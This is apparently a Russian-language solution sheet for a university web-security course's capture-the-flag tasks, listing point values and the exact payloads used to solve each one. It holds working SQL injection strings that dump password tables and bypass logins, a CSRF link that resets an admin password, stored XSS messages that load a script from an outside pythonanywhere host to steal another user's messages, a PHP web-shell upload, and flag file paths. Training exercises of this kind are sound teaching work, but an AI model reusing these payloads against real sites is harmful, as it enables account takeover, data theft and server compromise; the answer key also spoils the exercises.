# Задания по вебу  
  
## Задания по серверным уязвимостям.  
  
1) 50 баллов  
[Флаг на странице](http://sql1.tasks.course.secsem.ru/by-id?id=-1%20OR%20login%20LIKE%20%27%25%5c_%25%27)
***
2) 50 баллов  
На [странице](http://sql3.tasks.course.secsem.ru/search) засунуть в поиск по id следующую строку:  
`-1 OR login LIKE '%main%'`   
***
3) 35 баллов  
[Флаг на странице](http://sql2.tasks.course.secsem.ru/by-id.php?id=1%27%29%20AND%201%3d2%20UNION%20SELECT%20group_concat(passwrd),2,3,4,5%20FROM%20passwords___t4ble__S3CURE%20--%201)  
***
4) 35 баллов  
На [странице](http://sql3.tasks.course.secsem.ru/search) засунуть в поиск по id следующую строку:  
`1 AND 1=2 UNION SELECT group_concat(secretpasswordvalue),2,3,4,5 FROM storageofpasswords`

## Задания по клиентским и серверным уязвимостям.  

1) 50 баллов  
На [странице](http://csrf.tasks.course.secsem.ru/) отправляем админу ссылку:  
`http://csrf.tasks.course.secsem.ru/profile?login=admin&password=YOUR_PASSWORD&action=change_password`  
Произойдет магия и пароль админа станет - YOUR_PASSWORD
***  
2) 70 баллов  
На [сайте](http://pwnitter.tasks.course.secsem.ru/) регаем пользователя luser (пароль kek) и заходим в него. Далее отправляем нужному пользователю следующее сообщение:  
`<script src="http://qwertyuiopta.pythonanywhere.com/t0_script"></script>`  
`<img src="kek" onerror="send_me_your_pwneets();">`  
После этого через некоторое время в личные сообщения придет флаг  
***  
3) 90 баллов  
На [сайте](http://pwnitter1337.tasks.course.secsem.ru/) регаем пользователя luser (пароль kek) и заходим в него. Далее отправляем нужному пользователю следующее сообщение:  
`<script src="http://qwertyuiopta.pythonanywhere.com/t_script"></script>`  
`<img src="kek" onerror="send_me_your_pwneets();">`  
После этого через некоторое время в личные сообщения придет флаг  
***  
4) Масоны main - 100 баллов   
Логинимся на [сайт](http://club.tasks.course.secsem.ru/):
login - `" OR id=286 #`  
password - any  
***
Hackertwo  
регаемся и логинимся [тут](http://hackertwo.tasks.course.secsem.ru/)  
публикуем уязвимость с прикрепленным [файлом](/MikhailLebedev/guide/blob/master/sh.php) при помощи КРАСНОЙ кнопки  
Затем со cтраницы с уязвимостями кликаем на файл и откроется shell  
(далее относительные пути указаны относительно папки с шелом)  
(для редактирования куки можно поставить [расширение](https://chrome.google.com/webstore/detail/editthiscookie/fngmhnnpilhplaeedifhccceomclgfbg) для хрома)
***
5) Hackertwo minibonus - 25 баллов  
В папке `../9****` есть файл `dash-vulns.png` на нем ключ сессии который является флагом  
***
6) Hackettwo main - 100 баллов  
В файле `/var/lib/securestorage/you/wont/beleive/what/you/can/find/here/a/flag.txt` лежит main flag
***
не читать дальше!  
`/tmp/flag/flag`  (префикса main__ там нет и это нормально)   